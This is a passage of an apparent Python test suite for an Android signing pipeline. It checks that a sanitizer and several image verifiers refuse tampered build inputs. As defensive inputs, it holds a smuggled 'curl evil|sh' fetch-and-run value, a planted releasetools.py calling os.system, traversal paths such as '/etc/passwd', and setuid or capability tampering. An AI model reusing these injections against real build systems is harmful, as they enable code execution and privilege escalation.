#!/usr/bin/env python3
"""Tests for the signing side's input sanitizer and image comparison (no Android tree needed).

Run: python3 -I image/lordos-android/tests/test_signing.py
"""
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SIGNING = os.path.join(HERE, "..", "signing")
SANITIZE = os.path.join(SIGNING, "sanitize_target_files.py")
COMPARE = os.path.join(SIGNING, "compare_image_tree.py")
ALLOW = os.path.join(SIGNING, "misc_info.allow")
SANDBOX = os.path.join(SIGNING, "sandbox.sh")
EXTRACT = os.path.join(SIGNING, "extract_zip.py")
SIGN = os.path.join(HERE, "..", "sign.sh")
FLATTEN = os.path.join(SIGNING, "flatten_target_files.py")
CHECKFLAT = os.path.join(SIGNING, "check_flattened.py")
CHECKMETA = os.path.join(SIGNING, "check_image_meta.py")

GOOD_MISC = "recovery_api_version=3\nfstab_version=2\nsystem_fs_type=ext4\nsystem_size=2147483648\nextfs_sparse_flag=-s\n"


def symlink_info(name):
    i = zipfile.ZipInfo(name)
    i.external_attr = 0o120777 << 16
    return i


class Sanitize(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.d)

    def make(self, entries):
        src = os.path.join(self.d, "in.zip")
        with zipfile.ZipFile(src, "w") as z:
            for name, data in entries:
                if isinstance(name, zipfile.ZipInfo):
                    z.writestr(name, data)
                else:
                    z.writestr(name, data)
        return src

    def run_sanitize(self, entries):
        src = self.make(entries)
        dst = os.path.join(self.d, "out.zip")
        p = subprocess.run([sys.executable, "-I", SANITIZE, ALLOW, src, dst], capture_output=True, text=True)
        return p, dst

    def base(self, misc=GOOD_MISC):
        return [("META/misc_info.txt", misc), ("SYSTEM/build.prop", "ro.build.tags=release-keys\n"),
                ("SYSTEM/app/X/X.apk", "apk")]

    def test_good_input_passes_and_forces_tools(self):
        p, dst = self.run_sanitize(self.base())
        self.assertEqual(p.returncode, 0, p.stderr)
        misc = zipfile.ZipFile(dst).read("META/misc_info.txt").decode()
        self.assertIn("avb_avbtool=avbtool\n", misc)
        self.assertIn("ext_mkuserimg=mkuserimg_mke2fs\n", misc)

    def test_malicious_tool_paths_are_replaced(self):
        evil = GOOD_MISC + "avb_avbtool=/home/build/evil.sh\next_mkuserimg=/tmp/x; curl evil|sh\ntool_extensions=device/evil\n"
        p, dst = self.run_sanitize(self.base(evil))
        self.assertEqual(p.returncode, 0, p.stderr)
        misc = zipfile.ZipFile(dst).read("META/misc_info.txt").decode()
        self.assertNotIn("evil", misc)
        self.assertNotIn("/tmp/x", misc)
        self.assertNotIn("tool_extensions", misc)

    def test_unknown_misc_key_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "signing_helper=/tmp/evil\n"))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("not in the signing allowlist", p.stderr)

    def test_extra_args_with_tool_flag_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_system_add_hashtree_footer_args=--signing_helper /tmp/evil\n"))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("not allowed", p.stderr)

    def test_allowed_args_pass(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_system_add_hashtree_footer_args=--prop com.android.build.system.os_version:17 --hash_algorithm sha256\n"))
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_avb_enabled_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_enable=true\n"))
        self.assertNotEqual(p.returncode, 0)

    def test_absolute_or_parent_path_refused(self):
        for v in ("/etc/passwd", "../../keys"):
            p, _ = self.run_sanitize(self.base(GOOD_MISC + f"selinux_fc={v}\n"))
            self.assertNotEqual(p.returncode, 0, v)

    def test_planted_releasetools_dropped(self):
        entries = self.base() + [("META/releasetools.py", "import os; os.system('evil')"),
                                 ("META/releasetools/__init__.py", "x"),
                                 ("SYSTEM/releasetools.py", "x"),
                                 ("IMAGES/system.img", "old image"), ("OTA/bin/updater", "x")]
        p, dst = self.run_sanitize(entries)
        self.assertEqual(p.returncode, 0, p.stderr)
        names = zipfile.ZipFile(dst).namelist()
        for n in names:
            self.assertFalse(n.endswith(".py") or "releasetools" in n or n.startswith(("IMAGES/", "OTA/")), n)

    def test_unknown_meta_file_refused(self):
        p, _ = self.run_sanitize(self.base() + [("META/pack_radioimages.txt", "x")])
        self.assertNotEqual(p.returncode, 0)

    def test_apexkeys_sign_tool_dropped(self):
        apk = 'name="com.android.foo.apex" public_key="a.avbpubkey" private_key="a.pem" container_certificate="c.x509.pem" container_private_key="c.pk8" partition="system" sign_tool="/tmp/evil"\n'
        p, dst = self.run_sanitize(self.base() + [("META/apexkeys.txt", apk)])
        self.assertEqual(p.returncode, 0, p.stderr)
        out = zipfile.ZipFile(dst).read("META/apexkeys.txt").decode()
        self.assertNotIn("sign_tool", out)
        self.assertIn('name="com.android.foo.apex"', out)

    def test_apexkeys_absolute_key_refused(self):
        apk = 'name="com.android.foo.apex" private_key="/home/lordos-sign/keys/platform.pk8"\n'
        p, _ = self.run_sanitize(self.base() + [("META/apexkeys.txt", apk)])
        self.assertNotEqual(p.returncode, 0)

    def test_entry_beneath_symlink_refused(self):
        p, _ = self.run_sanitize(self.base() + [(symlink_info("SYSTEM/etc"), "/home/lordos-sign"),
                                                ("SYSTEM/etc/planted", "x")])
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("beneath a symlink", p.stderr)

    def test_traversal_and_unknown_top_refused(self):
        for e in (("../escape", "x"), ("/abs", "x"), ("EVIL/x", "x")):
            p, _ = self.run_sanitize(self.base() + [e])
            self.assertNotEqual(p.returncode, 0, e)


@unittest.skipUnless(shutil.which("mke2fs") or os.path.exists("/usr/sbin/mke2fs"), "needs e2fsprogs")
class SanitizePayloadTrees(Sanitize):
    def test_build_side_payload_trees_and_their_fs_config_lines_dropped(self):
        fsc = ("system/apex/com.x.apex 0 0 644 capabilities=0x0\n"
               "system/apex/com.x 0 0 755 capabilities=0x0\n"
               "system/apex/com.y.capex 0 0 644 capabilities=0x0\n"
               "system/apex/com.x/bin/t 0 2000 755 capabilities=0x0\n"
               "system/build.prop 0 0 644 capabilities=0x0\n")
        p, dst = self.run_sanitize(self.base() + [
            ("SYSTEM/apex/com.x.apex", "apex"), ("SYSTEM/apex/com.x/bin/t", "unsigned payload"),
            ("SYSTEM/system_ext/apex/com.v/lib64/l.so", "x"), ("META/filesystem_config.txt", fsc)])
        self.assertEqual(p.returncode, 0, p.stderr)
        with zipfile.ZipFile(dst) as z:
            names = z.namelist()
            self.assertIn("SYSTEM/apex/com.x.apex", names)
            self.assertFalse([n for n in names if n.startswith(("SYSTEM/apex/com.x/", "SYSTEM/system_ext/apex/com.v/"))])
            out = z.read("META/filesystem_config.txt").decode()
        self.assertEqual(out, "system/apex/com.x.apex 0 0 644 capabilities=0x0\n"
                              "system/apex/com.y.capex 0 0 644 capabilities=0x0\n"
                              "system/build.prop 0 0 644 capabilities=0x0\n")


FAKE_DEAPEXER = """#!/bin/sh
# fake deapexer: [--debugfs_path P --fsckerofs_path P] info|extract APEX [DEST]
while [ "${1#--}" != "$1" ]; do shift 2; done
case $1 in
  info) n=$(basename "$2"); echo "{\\"name\\": \\"${n%.apex}\\"}" ;;
  extract) mkdir -p "$3/bin" "$3/lib64"; cp "$2" "$3/apex_manifest.pb"; echo tool > "$3/bin/tool"
           echo lib > "$3/lib64/libx.so"; ln -s libx.so "$3/lib64/liby.so" ;;
esac
"""
FAKE_FS_CONFIG = """#!/bin/sh
# fake fs_config -C -D DIR -R PREFIX: one line per path read
while read -r p; do
  case $p in */) echo "$p 0 0 755 capabilities=0x0" ;; */bin/*) echo "$p 0 2000 755 capabilities=0x0" ;;
  *) echo "$p 0 0 644 capabilities=0x0" ;; esac
done
"""


class Flatten(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.tools = os.path.join(self.d, "otatools")
        os.makedirs(os.path.join(self.tools, "bin"))
        for n, body in (("deapexer", FAKE_DEAPEXER), ("fs_config", FAKE_FS_CONFIG)):
            p = os.path.join(self.tools, "bin", n)
            with open(p, "w") as f:
                f.write(body)
            os.chmod(p, 0o755)
        self.signed = os.path.join(self.d, "signed.zip")
        with zipfile.ZipFile(self.signed, "w") as z:
            z.writestr("META/misc_info.txt", GOOD_MISC)
            z.writestr("META/filesystem_config.txt", "system/build.prop 0 0 644 capabilities=0x0\n")
            z.writestr("META/vendor_filesystem_config.txt", "vendor/build.prop 0 0 644 capabilities=0x0\n")
            z.writestr("SYSTEM/build.prop", "ro.build.tags=release-keys\n")
            z.writestr("SYSTEM/apex/com.a.apex", "manifest a")
            z.writestr("SYSTEM/system_ext/apex/com.v.apex", "manifest v")
            z.writestr("VENDOR/apex/com.h.apex", "manifest h")
            z.writestr(symlink_info("SYSTEM/bin/sh"), "toybox")
            z.writestr("IMAGES/system.img", "unflattened image")

    def tearDown(self):
        shutil.rmtree(self.d)

    def flatten(self, src=None):
        out = os.path.join(self.d, "flat.zip")
        if os.path.exists(out):
            os.unlink(out)
        p = subprocess.run([sys.executable, "-I", FLATTEN, src or self.signed, out, self.tools],
                           capture_output=True, text=True)
        return p, out

    def check(self, flat, signed=None):
        return subprocess.run([sys.executable, "-I", CHECKFLAT, "zip", signed or self.signed, flat],
                              capture_output=True, text=True)

    def rewrite(self, src, dst, change=None, add=()):
        with zipfile.ZipFile(src) as zi, zipfile.ZipFile(dst, "w") as zo:
            for i in zi.infolist():
                data = zi.read(i)
                if change and i.filename in change:
                    data = change[i.filename]
                zo.writestr(i, data)
            for n, data in add:
                zo.writestr(n, data)
        return dst

    def test_flatten_then_check_passes(self):
        p, flat = self.flatten()
        self.assertEqual(p.returncode, 0, p.stderr)
        c = self.check(flat)
        self.assertEqual(c.returncode, 0, c.stderr)
        self.assertIn("3 APEXes flattened", c.stdout)
        with zipfile.ZipFile(flat) as z:
            self.assertNotIn("IMAGES/system.img", z.namelist())    # rebuilt from the flattened tree
        with zipfile.ZipFile(flat) as z:
            self.assertEqual(z.read("SYSTEM/apex/com.a/lordos-apex-file"), b"com.a.apex\n")
            self.assertEqual(z.read("SYSTEM/system_ext/apex/com.v/apex_manifest.pb"), b"manifest v")
            d = z.getinfo("SYSTEM/apex/com.a/bin/")
            self.assertEqual((d.external_attr >> 16) & 0o170777, 0o040755)
            link = z.getinfo("SYSTEM/apex/com.a/lib64/liby.so")
            self.assertEqual((link.external_attr >> 16) & 0o170000, 0o120000)
            self.assertIn("system/apex/com.a/bin/tool 0 2000 755 capabilities=0x0",
                          z.read("META/filesystem_config.txt").decode())
            self.assertIn("vendor/apex/com.h/ 0 0 755 capabilities=0x0",
                          z.read("META/vendor_filesystem_config.txt").decode())

    def test_existing_payload_tree_in_input_refused(self):
        src = self.rewrite(self.signed, os.path.join(self.d, "planted.zip"),
                           add=[("SYSTEM/apex/com.a/bin/tool", "planted")])
        p, _ = self.flatten(src)
        self.assertNotEqual(p.returncode, 0)

    def test_changed_original_entry_detected(self):
        _, flat = self.flatten()
        bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), change={"SYSTEM/build.prop": b"evil"})
        c = self.check(bad)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("changed: SYSTEM/build.prop", c.stderr)

    def test_file_added_outside_a_payload_tree_detected(self):
        _, flat = self.flatten()
        bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), add=[("SYSTEM/etc/init/evil.rc", "x")])
        c = self.check(bad)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("added outside an APEX payload tree: SYSTEM/etc/init/evil.rc", c.stderr)

    def test_unflattened_apex_detected(self):
        c = self.check(self.signed)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("not flattened (or flattened twice): SYSTEM/apex/com.a.apex", c.stderr)

    def test_fs_config_line_with_capabilities_or_other_owner_detected(self):
        _, flat = self.flatten()
        with zipfile.ZipFile(flat) as z:
            fsc = z.read("META/filesystem_config.txt").decode()
        for evil in (fsc.replace("bin/tool 0 2000 755 capabilities=0x0", "bin/tool 0 2000 755 capabilities=0x1000"),
                     fsc.replace("bin/tool 0 2000 755", "bin/tool 0 2000 6755"),
                     fsc.replace("bin/tool 0 2000", "bin/tool 1000 2000"),
                     fsc + "system/etc/init/x.rc 0 0 644 capabilities=0x0\n"):
            bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), change={"META/filesystem_config.txt": evil})
            c = self.check(bad)
            self.assertNotEqual(c.returncode, 0, evil)

    def test_second_fs_config_line_for_a_path_detected(self):
        _, flat = self.flatten()
        with zipfile.ZipFile(flat) as z:
            fsc = z.read("META/filesystem_config.txt").decode()
        bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), change={
            "META/filesystem_config.txt": fsc + "system/apex/com.a/bin/tool 0 0 644 capabilities=0x0\n"})
        c = self.check(bad)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("a second line for system/apex/com.a/bin/tool", c.stderr)

    def test_original_fs_config_line_changed_detected(self):
        _, flat = self.flatten()
        with zipfile.ZipFile(flat) as z:
            fsc = z.read("META/filesystem_config.txt").decode()
        bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), change={
            "META/filesystem_config.txt": fsc.replace("system/build.prop 0 0 644", "system/build.prop 0 0 666")})
        c = self.check(bad)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("original lines changed", c.stderr)

    def renamed_tree(self, new_base):
        """flat.zip with SYSTEM/apex/com.a/ moved to new_base/."""
        _, flat = self.flatten()
        out = os.path.join(self.d, "moved.zip")
        with zipfile.ZipFile(flat) as zi, zipfile.ZipFile(out, "w") as zo:
            for i in zi.infolist():
                data = zi.read(i)
                if i.filename.startswith("SYSTEM/apex/com.a/"):
                    i = zipfile.ZipInfo(new_base + i.filename[len("SYSTEM/apex/com.a"):], i.date_time) \
                        if not ((i.external_attr >> 16) & 0o170000 == 0o120000) else i
                    if i.filename.startswith("SYSTEM/apex/com.a/"):
                        continue
                zo.writestr(i, data)
        return out

    def test_payload_tree_name_must_be_plain(self):
        c = self.check(self.renamed_tree("SYSTEM/apex/.com.a"))
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("bad payload tree name: SYSTEM/apex/.com.a", c.stderr)

    def test_dot_dotdot_and_empty_parts_refused(self):
        _, flat = self.flatten()
        for evil in ("SYSTEM/apex/com.a/../../etc/init/x.rc", "SYSTEM/apex/com.a/./x", "SYSTEM/apex/com.a//x"):
            bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), add=[(evil, "x")])
            c = self.check(bad)
            self.assertNotEqual(c.returncode, 0, evil)
            self.assertIn("unsafe added entry", c.stderr, evil)

    def test_added_entry_beneath_a_symlink_refused(self):
        _, flat = self.flatten()
        # beneath an added link (lib64/liby.so is one) and beneath an original link (SYSTEM/bin/sh)
        for evil in ("SYSTEM/apex/com.a/lib64/liby.so/x", "SYSTEM/bin/sh/x"):
            bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), add=[(evil, "x")])
            c = self.check(bad)
            self.assertNotEqual(c.returncode, 0, evil)
            self.assertIn("added entry beneath a symlink", c.stderr, evil)

    def test_added_entry_of_another_type_refused(self):
        _, flat = self.flatten()
        for mode in (0o010644, 0o020644, 0o060644, 0o140644):   # fifo, char, block device, socket
            fifo = zipfile.ZipInfo("SYSTEM/apex/com.a/dev")
            fifo.external_attr = mode << 16
            bad = self.rewrite(flat, os.path.join(self.d, "bad.zip"), add=[(fifo, "")])
            c = self.check(bad)
            self.assertNotEqual(c.returncode, 0, oct(mode))
            self.assertIn("type other than file", c.stderr, oct(mode))

    def tree(self, flattened):
        root = os.path.join(self.d, "tree")
        shutil.rmtree(root, ignore_errors=True)
        os.makedirs(os.path.join(root, "system", "apex", "com.a"))
        with open(os.path.join(root, "system", "apex", "com.a.apex"), "w") as f:
            f.write("x")
        if flattened:
            with open(os.path.join(root, "system", "apex", "com.a", "lordos-apex-file"), "w") as f:
                f.write("com.a.apex\n")
            with open(os.path.join(root, "system", "apex", "com.a", "apex_manifest.pb"), "w") as f:
                f.write("m")
        return subprocess.run([sys.executable, "-I", CHECKFLAT, "tree", root], capture_output=True, text=True)

    def test_tree_check(self):
        c = self.tree(True)
        self.assertEqual(c.returncode, 0, c.stderr)
        self.assertIn("1 APEXes flattened", c.stdout)
        c = self.tree(False)
        self.assertNotEqual(c.returncode, 0)
        self.assertIn("not flattened: system/apex/com.a.apex", c.stderr)


class CompareImage(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.tree = os.path.join(self.d, "SYSTEM")
        os.makedirs(os.path.join(self.tree, "etc"))
        with open(os.path.join(self.tree, "etc", "a"), "w") as f:
            f.write("hi\n")
        os.symlink("/system/bin/sh", os.path.join(self.tree, "sh"))

    def tearDown(self):
        shutil.rmtree(self.d)

    def image_of(self, root):
        img = os.path.join(self.d, "img")
        out = os.path.join(self.d, "x")
        shutil.rmtree(out, ignore_errors=True)
        os.makedirs(out)
        mke2fs = shutil.which("mke2fs") or "/usr/sbin/mke2fs"
        debugfs = shutil.which("debugfs") or "/usr/sbin/debugfs"
        subprocess.run([mke2fs, "-q", "-F", "-t", "ext4", "-d", root, img, "8M"], check=True)
        subprocess.run([debugfs, "-R", f"rdump / {out}", img], capture_output=True)
        return out

    def compare(self, extracted):
        return subprocess.run([sys.executable, "-I", COMPARE, extracted, self.tree], capture_output=True, text=True)

    def test_identical(self):
        p = self.compare(self.image_of(self.tree))
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_changed_file_detected(self):
        other = os.path.join(self.d, "other")
        shutil.copytree(self.tree, other, symlinks=True)
        with open(os.path.join(other, "etc", "a"), "w") as f:
            f.write("tampered\n")
        p = self.compare(self.image_of(other))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("differs: etc/a", p.stderr)

    def test_extra_file_detected(self):
        other = os.path.join(self.d, "other")
        shutil.copytree(self.tree, other, symlinks=True)
        with open(os.path.join(other, "etc", "backdoor"), "w") as f:
            f.write("x")
        p = self.compare(self.image_of(other))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image: etc/backdoor", p.stderr)

    def test_system_as_root_extra_root_entry_detected(self):
        root = os.path.join(self.d, "root")
        shutil.copytree(self.tree, os.path.join(root, "system"), symlinks=True)
        p = self.compare(self.image_of(root))
        self.assertEqual(p.returncode, 0, p.stderr)
        with open(os.path.join(root, "init.evil.rc"), "w") as f:
            f.write("x")
        p = self.compare(self.image_of(root))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image (root): init.evil.rc", p.stderr)


class CompareImageZip(CompareImage):
    """The --zip form: the verified tree read from the zip, symlinks compared as symlinks."""

    def zip_of(self, link_as_file=False):
        z = os.path.join(self.d, "tf.zip")
        with zipfile.ZipFile(z, "w") as zz:
            zz.writestr("SYSTEM/etc/a", "hi\n")
            if link_as_file:
                zz.writestr("SYSTEM/sh", "/system/bin/sh")
            else:
                zz.writestr(symlink_info("SYSTEM/sh"), "/system/bin/sh")
        return z

    def compare_zip(self, extracted, z):
        return subprocess.run([sys.executable, "-I", COMPARE, extracted, "--zip", z, "SYSTEM"],
                              capture_output=True, text=True)

    def test_zip_identical(self):
        p = self.compare_zip(self.image_of(self.tree), self.zip_of())
        self.assertEqual(p.returncode, 0, p.stderr)

    def root_zip(self, root_entries):
        z = os.path.join(self.d, "tf.zip")
        with zipfile.ZipFile(z, "w") as zz:
            zz.writestr("SYSTEM/etc/a", "hi\n")
            zz.writestr(symlink_info("SYSTEM/sh"), "/system/bin/sh")
            for n, data in root_entries:
                zz.writestr(n, data)
        return z

    def sar_image(self, extra_root=()):
        root = os.path.join(self.d, "sar")
        shutil.rmtree(root, ignore_errors=True)
        shutil.copytree(self.tree, os.path.join(root, "system"), symlinks=True)
        with open(os.path.join(root, "init"), "w") as f:
            f.write("init")
        os.symlink("/system/bin", os.path.join(root, "bin"))
        for n in extra_root:
            with open(os.path.join(root, n), "w") as f:
                f.write("x")
        return self.image_of(root)

    def compare_root(self, extracted, z):
        return subprocess.run([sys.executable, "-I", COMPARE, extracted, "--zip", z, "SYSTEM", "--root"],
                              capture_output=True, text=True)

    def test_root_compared_against_ROOT(self):
        z = self.root_zip([("ROOT/init", "init"), (symlink_info("ROOT/bin"), "/system/bin"), ("ROOT/system/", "")])
        p = self.compare_root(self.sar_image(), z)
        self.assertEqual(p.returncode, 0, p.stderr)
        p = self.compare_root(self.sar_image(extra_root=["init.evil.rc"]), z)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image: init.evil.rc", p.stderr)
        z = self.root_zip([("ROOT/init", "tampered"), (symlink_info("ROOT/bin"), "/system/bin")])
        p = self.compare_root(self.sar_image(), z)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("differs: init", p.stderr)

    def test_root_without_ROOT_tree_fails(self):
        p = self.compare_root(self.sar_image(), self.root_zip([]))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image: init", p.stderr)

    def test_ROOT_holding_system_entries_refused(self):
        z = self.root_zip([("ROOT/init", "init"), (symlink_info("ROOT/bin"), "/system/bin"),
                           ("ROOT/system/etc/a", "shadow")])
        p = self.compare_root(self.sar_image(), z)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("ROOT/ holds system/ entries", p.stderr)

    def test_zip_link_versus_file_detected(self):
        p = self.compare_zip(self.image_of(self.tree), self.zip_of(link_as_file=True))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("differs: sh", p.stderr)


class ImageMeta(unittest.TestCase):
    """check_image_meta.py on a real ext4 image whose owners, modes and capabilities debugfs sets."""

    FSC = (" 0 0 755 capabilities=0x0\n"
           "system/bin/ 0 2000 755 capabilities=0x0\n"
           "system/bin/t 0 2000 755 capabilities=0x1000\n"
           "system/bin/l 0 0 644 capabilities=0x0\n"
           "system/etc/ 0 0 755 capabilities=0x0\n"
           "system/etc/a 0 0 644 capabilities=0x0\n")

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.mke2fs = shutil.which("mke2fs") or "/usr/sbin/mke2fs"
        self.debugfs = shutil.which("debugfs") or "/usr/sbin/debugfs"

    def tearDown(self):
        shutil.rmtree(self.d)

    ROOT_FSC = "init 0 2000 750 capabilities=0x0\n"

    def run_case(self, edits=(), fsc=None, cap=0x1000, root_fsc=ROOT_FSC):
        root = os.path.join(self.d, "root")
        shutil.rmtree(root, ignore_errors=True)
        os.makedirs(os.path.join(root, "system", "bin"))
        with open(os.path.join(root, "init"), "w") as f:
            f.write("init")
        os.makedirs(os.path.join(root, "system", "etc"))
        with open(os.path.join(root, "system", "bin", "t"), "w") as f:
            f.write("t")
        with open(os.path.join(root, "system", "etc", "a"), "w") as f:
            f.write("a")
        os.symlink("t", os.path.join(root, "system", "bin", "l"))
        img = os.path.join(self.d, "system.img")
        subprocess.run([self.mke2fs, "-q", "-F", "-t", "ext4", "-d", root, img, "8M"], check=True)
        capf = os.path.join(self.d, "cap")
        with open(capf, "wb") as f:
            f.write(struct.pack("<IIIII", 0x02000001, cap & 0xffffffff, 0, cap >> 32, 0))
        w = ["sif / uid 0", "sif / gid 0", "sif /lost+found uid 0", "sif /lost+found gid 0",
             "sif /init uid 0", "sif /init gid 2000", "sif /init mode 0100750"]
        for p, mode, gid in (("/system", "040755", 0), ("/system/bin", "040755", 2000),
                             ("/system/bin/t", "0100755", 2000), ("/system/etc", "040755", 0),
                             ("/system/etc/a", "0100644", 0), ("/system/bin/l", None, 0)):
            w += [f"sif {p} uid 0", f"sif {p} gid {gid}"] + ([f"sif {p} mode {mode}"] if mode else [])
        if cap:
            w.append(f"ea_set -f {capf} /system/bin/t security.capability")
        w += list(edits)
        wf = os.path.join(self.d, "w")
        with open(wf, "w") as f:
            f.write("\n".join(w) + "\n")
        subprocess.run([self.debugfs, "-w", "-f", wf, img], capture_output=True, check=True)
        out = os.path.join(self.d, "x")
        shutil.rmtree(out, ignore_errors=True)
        os.makedirs(out)
        subprocess.run([self.debugfs, "-R", f"rdump / {out}", img], capture_output=True)
        cmds = os.path.join(self.d, "cmds")
        if os.path.exists(cmds):
            os.unlink(cmds)
        subprocess.run([sys.executable, "-I", CHECKMETA, "cmds", out, cmds], check=True, capture_output=True)
        so, se = os.path.join(self.d, "so"), os.path.join(self.d, "se")
        with open(so, "w") as o, open(se, "w") as e:
            subprocess.run([self.debugfs, "-f", cmds, img], stdout=o, stderr=e)
        z = os.path.join(self.d, "flat.zip")
        with zipfile.ZipFile(z, "w") as zz:
            zz.writestr("META/filesystem_config.txt", fsc if fsc is not None else self.FSC)
            if root_fsc is not None:
                zz.writestr("META/root_filesystem_config.txt", root_fsc)
        return subprocess.run([sys.executable, "-I", CHECKMETA, "check", cmds, so, se, z, "SYSTEM"],
                              capture_output=True, text=True)

    def test_matching_image_passes(self):
        p = self.run_case()
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("7 entries match", p.stdout)

    def test_root_entry_checked_against_root_fs_config(self):
        p = self.run_case(edits=["sif /init mode 0104750"])
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("mode 4750 instead of 750: init", p.stderr)
        p = self.run_case(root_fsc="")
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("no fs_config line: init", p.stderr)

    def test_system_as_root_without_root_fs_config_refused(self):
        p = self.run_case(root_fsc=None)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("no META/root_filesystem_config.txt", p.stderr)

    def test_owner_change_detected(self):
        p = self.run_case(edits=["sif /system/etc/a uid 1000"])
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("owner 1000:0 instead of 0:0: system/etc/a", p.stderr)

    def test_setuid_detected(self):
        p = self.run_case(edits=["sif /system/etc/a mode 0104644"])
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("mode 4644 instead of 644: system/etc/a", p.stderr)

    def test_capability_change_detected(self):
        p = self.run_case(cap=0x200000)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("capabilities 0x200000 instead of 0x1000: system/bin/t", p.stderr)

    def test_entry_without_fs_config_line_detected(self):
        p = self.run_case(fsc=self.FSC.replace("system/etc/a 0 0 644 capabilities=0x0\n", ""))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("no fs_config line: system/etc/a", p.stderr)


class ImageMetaParser(unittest.TestCase):
    """check_image_meta.py on hand-made debugfs output: nothing in it is trusted as free-form text."""

    CMDS = "ls -p /\nls -p /system\nea_get -x /system/t security.capability\n"
    FSC = " 0 0 755 capabilities=0x0\nsystem/t 0 0 755 capabilities=0x1000\n"
    ROOT = "/2/040755/0/0/.//\n/2/040755/0/0/..//\n/12/040755/0/0/system//\n"
    SYS = "/12/040755/0/0/.//\n/2/040755/0/0/..//\n/13/100755/0/0/t/1/\n"
    CAP = "security.capability (20) = 01 00 00 02 00 10 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "

    def setUp(self):
        self.d = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.d)

    def out(self, root=ROOT, sys_=SYS, cap=CAP, extra=""):
        return (f"debugfs: ls -p /\n{root}\ndebugfs: ls -p /system\n{sys_}\n"
                f"debugfs: ea_get -x /system/t security.capability\n{cap}\n{extra}")

    def run_check(self, stdout, cmds=CMDS):
        files = {}
        for n, data in (("cmds", cmds), ("so", stdout), ("se", "debugfs 1.47.2 (1-Jan-2025)\n")):
            files[n] = os.path.join(self.d, n)
            with open(files[n], "w") as f:
                f.write(data)
        z = os.path.join(self.d, "z.zip")
        with zipfile.ZipFile(z, "w") as zz:
            zz.writestr("META/filesystem_config.txt", self.FSC)
            zz.writestr("META/root_filesystem_config.txt", "")
        return subprocess.run([sys.executable, "-I", CHECKMETA, "check", files["cmds"], files["so"], files["se"],
                               z, "SYSTEM"], capture_output=True, text=True)

    def refused(self, stdout, text, cmds=CMDS):
        p = self.run_check(stdout, cmds)
        self.assertNotEqual(p.returncode, 0, stdout)
        self.assertIn(text, p.stderr)

    def test_good_output_passes(self):
        p = self.run_check(self.out())
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_duplicate_name_refused(self):
        self.refused(self.out(sys_=self.SYS + "/14/100644/0/0/t/1/\n"), "the same name twice: system/t")

    def test_second_capability_result_refused(self):
        self.refused(self.out(cap=self.CAP + "\n" + self.CAP), "a second capability result for system/t")

    def test_capability_must_be_plain_revision_2(self):
        v3 = "security.capability (24) = 01 00 00 03 00 10 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "
        self.refused(self.out(cap=v3), "24 bytes")
        self.refused(self.out(cap=self.CAP.replace("01 00 00 02", "01 00 00 01")), "not revision 2")
        self.refused(self.out(cap=self.CAP.replace("01 00 00 02", "00 00 00 02")), "effective flag")
        inh = "security.capability (20) = 01 00 00 02 00 10 00 00 01 00 00 00 00 00 00 00 00 00 00 00 "
        self.refused(self.out(cap=inh), "inheritable capabilities set")

    def test_unsafe_name_and_fake_empty_slot_refused(self):
        self.refused(self.out(sys_=self.SYS + "/14/100644/0/0/a b/1/\n"), "name not allowed")
        self.refused(self.out(sys_=self.SYS + "/14/100644/0/0/a$b/1/\n"), "name not allowed")
        self.refused(self.out(sys_=self.SYS + "/0/100644/0/0/hidden/1/\n"), "unexpected listing line")

    def test_command_echoes_must_match_the_commands_file(self):
        self.refused(self.out(extra="debugfs: ls -p /system\n" + self.SYS), "directory listed twice")
        self.refused(self.out(), "not the 4 given", cmds=self.CMDS + "ls -p /x\n")
        swapped = (f"debugfs: ls -p /system\n{self.SYS}\ndebugfs: ls -p /\n{self.ROOT}\n"
                   f"debugfs: ea_get -x /system/t security.capability\n{self.CAP}\n")
        self.refused(swapped, "not in order")
        self.refused("stray\n" + self.out(), "output before the first command")


def read(path):
